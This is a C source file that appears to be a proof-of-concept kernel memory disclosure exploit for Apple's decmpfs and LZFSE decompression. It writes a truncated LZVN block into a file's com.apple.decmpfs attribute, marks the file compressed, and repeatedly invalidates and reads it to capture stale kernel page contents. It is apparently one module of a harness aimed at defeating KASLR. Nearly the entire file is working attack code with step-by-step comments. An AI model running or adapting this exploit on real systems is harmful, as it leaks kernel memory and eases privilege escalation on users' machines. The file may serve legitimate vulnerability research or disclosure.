/* leak.c: libcompression: an LZFSE stream that ends inside a "bvxn" block is
 * reported as fully decoded, so a compressed file reads back as the freed
 * pages decmpfs decompressed into.
 *
 * compression_decode_buffer(COMPRESSION_LZFSE) returns the whole destination
 * size when an LZVN block's payload is cut short, having written almost none
 * of it. A UF_COMPRESSED file whose com.apple.decmpfs holds such a stream
 * therefore reads back 65536 bytes of which only the first few are the file's
 * own plaintext. The rest is what the pages AppleFSCompressionTypeZlib.kext
 * decompressed into held when the VM free list handed them over.
 *
 *   [1] Compress 698 bytes with LZFSE (one "bvxn" block) and drop the last 22.
 *   [2] Create the file, set com.apple.decmpfs (type 11, uncompressed_size
 *       65536, the stream inline) and UF_COMPRESSED, and map it shared.
 *   [3] msync(MS_INVALIDATE), then read(2) the file.
 */
#define _DARWIN_C_SOURCE
#include <compression.h>
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/xattr.h>
#include <unistd.h>

#include "leak.h"
#include "kaslr_log.h"

#define printf(...) kslide_logf(0, __VA_ARGS__)
#define fprintf(stream, ...) kslide_logf((stream) == stderr, __VA_ARGS__)
#define perror(label) kslide_log_perror(label)

#define SIZE    65536u  /* uncompressed_size */
#define PLAIN   698u    /* bytes the "bvxn" block really holds */
#define CUT     22u     /* bytes dropped from the end of the stream */
#define MAXMISS 64      /* consecutive failed reads that mean it is fixed */

const char *leak_usage = "<writable dir>";
const char *leak_unit = "read";
int leak_step = 3;
size_t leak_cap = SIZE;

/* buf[0] is file offset 0. read(2) copies out of the file's page cache, and
 * decmpfs decompressed into those 16 KiB pages straight off the VM free list;
 * file offset 0 is the first byte of the first of them. So buf[0] sits at
 * offset 0 in its kernel page, and the 65536 bytes cut back into four whole
 * pages. */
size_t leak_kpage_off = 0;

static unsigned char plain[PLAIN];
static char path[1024];
static int fd = -1;
static void *map = MAP_FAILED;
static int miss;

int leak_setup(int argc, char **argv)
{
	unsigned char stream[PLAIN + 256];
	unsigned char x[16 + sizeof stream];
	uint32_t magic = 0x636d7066, type = 11;  /* 'fpmc', LZFSE in the xattr */
	uint64_t usize = SIZE;
	size_t slen;

	if (argc < 1) {
		fprintf(stderr, "need %s\n", leak_usage);
		return 2;
	}

	/* [1] */
	for (unsigned i = 0; i < PLAIN; i++)
		plain[i] = (unsigned char)(0x80 + i % 26);
	slen = compression_encode_buffer(stream, sizeof stream, plain, PLAIN, NULL,
	    COMPRESSION_LZFSE);
	if (slen <= CUT + 12 || memcmp(stream, "bvxn", 4) != 0) {
		fprintf(stderr, "encoder did not produce a single LZVN block (len %zu)\n",
			slen);
		return 2;
	}
	slen -= CUT;
	printf("[1] LZFSE stream: one \"bvxn\" block for %u bytes, last %u bytes "
	       "dropped -> %zu bytes\n", PLAIN, CUT, slen);

	/* [2] */
	memcpy(x, &magic, 4);
	memcpy(x + 4, &type, 4);
	memcpy(x + 8, &usize, 8);
	memcpy(x + 16, stream, slen);
	snprintf(path, sizeof path, "%s/lzfse_short_block.%d", argv[0], getpid());
	fd = open(path, O_CREAT | O_TRUNC | O_RDWR, 0600);
	if (fd < 0) {
		perror(path);
		return 2;
	}
	close(fd);
	fd = -1;
	if (setxattr(path, "com.apple.decmpfs", x, 16 + slen, 0, XATTR_NOFOLLOW) ||
	    chflags(path, UF_COMPRESSED)) {
		perror("setxattr/chflags");
		leak_teardown();
		return 2;
	}
	/* The mapping exists only so msync can drop the file's cached pages, so
	 * that each read decompresses into fresh ones. */
	fd = open(path, O_RDONLY);
	if (fd >= 0)
		map = mmap(NULL, SIZE, PROT_READ, MAP_SHARED, fd, 0);
	if (map == MAP_FAILED) {
		perror("open/mmap");
		leak_teardown();
		return 2;
	}
	printf("[2] %s: uncompressed_size=%u, type 11, UF_COMPRESSED, mapped shared\n",
	       path, SIZE);
	miss = 0;
	return 0;
}

/* [3] */
ssize_t leak_once(unsigned char *buf)
{
	ssize_t got;

	if (map == MAP_FAILED)
		return -2;
	msync(map, SIZE, MS_INVALIDATE);
	got = pread(fd, buf, SIZE, 0);
	if (got <= 0)
		return ++miss > MAXMISS ? -2 : -1;  /* every read failing: fixed */
	miss = 0;
	return got;
}

int leak_expected(const unsigned char *buf, size_t off)
{
	return buf[off] == 0 || (off < PLAIN && buf[off] == plain[off]);
}

/* The app can run again in the same process: reset everything here. */
void leak_teardown(void)
{
	if (map != MAP_FAILED)
		munmap(map, SIZE);
	map = MAP_FAILED;
	if (fd >= 0)
		close(fd);
	fd = -1;
	if (path[0])
		unlink(path);
	path[0] = 0;
	miss = 0;
}

